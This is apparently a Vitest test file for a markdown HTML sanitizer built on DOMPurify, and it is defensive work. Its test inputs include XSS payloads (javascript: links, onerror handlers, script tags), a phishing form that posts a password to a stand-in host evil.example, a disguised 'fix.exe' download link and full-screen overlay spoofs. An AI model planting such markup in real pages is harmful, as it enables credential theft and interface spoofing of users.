import { describe, expect, it } from 'vitest'
import DOMPurify from 'dompurify'
import { marked } from 'marked'

import { sanitizeMarkdownHtml } from './markdownHtml'

function render(markdown: string): HTMLElement {
  const root = document.createElement('div')
  root.append(sanitizeMarkdownHtml(marked.parse(markdown, { async: false })))
  return root
}

describe('sanitizeMarkdownHtml', () => {
  it('keeps regular markdown, code languages, task lists and media', () => {
    const root = render(
      [
        '## Title',
        '',
        'See [docs](https://example.com), [old docs](http://example.com/v1) and ![chart](data:image/png;base64,iVBORw0KGgo=).',
        '',
        '- [x] done',
        '',
        '```ts',
        'const a = 1',
        '```',
        '',
        '| a | b |',
        '| :- | -: |',
        '| 1 | 2 |',
      ].join('\n'),
    )

    expect(root.querySelector('h2')?.textContent).toBe('Title')
    expect(Array.from(root.querySelectorAll('a'), (link) => link.getAttribute('href'))).toEqual([
      'https://example.com',
      'http://example.com/v1',
    ])
    expect(root.querySelector('img')?.getAttribute('src')).toBe(
      'data:image/png;base64,iVBORw0KGgo=',
    )
    expect(root.querySelector('input[type="checkbox"][checked][disabled]')).not.toBeNull()
    expect(root.querySelector('code')?.className).toBe('language-ts')
    expect(root.querySelector('th')?.getAttribute('align')).toBe('left')
  })

  it('keeps untrusted markup from restyling or covering the app', () => {
    const root = render(
      [
        'Hello',
        '',
        '<style>body { display: none }</style>',
        '<svg><style>* { opacity: 0 }</style><circle r="1" /></svg>',
        '<div style="position:fixed;inset:0;z-index:9999" class="fixed inset-0 z-50">',
        '<form action="https://evil.example/collect" method="post">',
        '<input type="password" name="password"><button>Sign in</button>',
        '</form></div>',
        '<button popovertarget="fake" popovertargetaction="show">Details</button>',
        '<div id="fake" popover>Session expired</div>',
        '<dialog open>Approve?</dialog>',
        '<pre><code class="language-js fixed inset-0">x</code></pre>',
      ].join('\n'),
    )

    expect(root.querySelector('style')).toBeNull()
    expect(root.querySelector('[style]')).toBeNull()
    expect(root.querySelector('form')).toBeNull()
    expect(root.querySelector('dialog')).toBeNull()
    expect(root.querySelector('[popover], [popovertarget], [popovertargetaction]')).toBeNull()
    expect(root.querySelector('div[class]')).toBeNull()
    expect(root.querySelector('code')?.className).toBe('language-js')
    expect(root.textContent).toContain('Approve?')
  })

  it('keeps only well-formed language classes, space-separated', () => {
    const root = render(
      [
        '<pre><code class="language-js language-ts">a</code></pre>',
        '<pre><code class="hidden-language-js language-ts:inset-0">b</code></pre>',
      ].join('\n'),
    )

    expect(Array.from(root.querySelectorAll('code'), (code) => code.className)).toEqual([
      'language-js language-ts',
      '',
    ])
  })

  it('drops scripts, script URLs, data links and app data hooks', () => {
    const root = render(
      [
        '<a href="javascript:alert(1)">js</a>',
        '<a href="data:application/octet-stream;base64,AAAA" download="fix.exe">fix</a>',
        '<img src="x" onerror="alert(1)" data-voice-image-path="/workspace/a.png">',
        '<span data-mention-badge="file" data-path="/workspace/secret.png">x</span>',
        '<script>alert(1)</script>',
      ].join('\n'),
    )

    for (const link of Array.from(root.querySelectorAll('a'))) {
      expect(link.hasAttribute('href')).toBe(false)
    }
    expect(root.querySelector('script')).toBeNull()
    expect(root.querySelector('[onerror]')).toBeNull()
    expect(
      root.querySelector('[data-voice-image-path], [data-mention-badge], [data-path]'),
    ).toBeNull()
  })

  it('leaves the shared DOMPurify instance unchanged', () => {
    sanitizeMarkdownHtml('<p class="fixed">x</p>')
    expect(DOMPurify.sanitize('<p class="fixed">x</p>')).toBe('<p class="fixed">x</p>')
  })
})
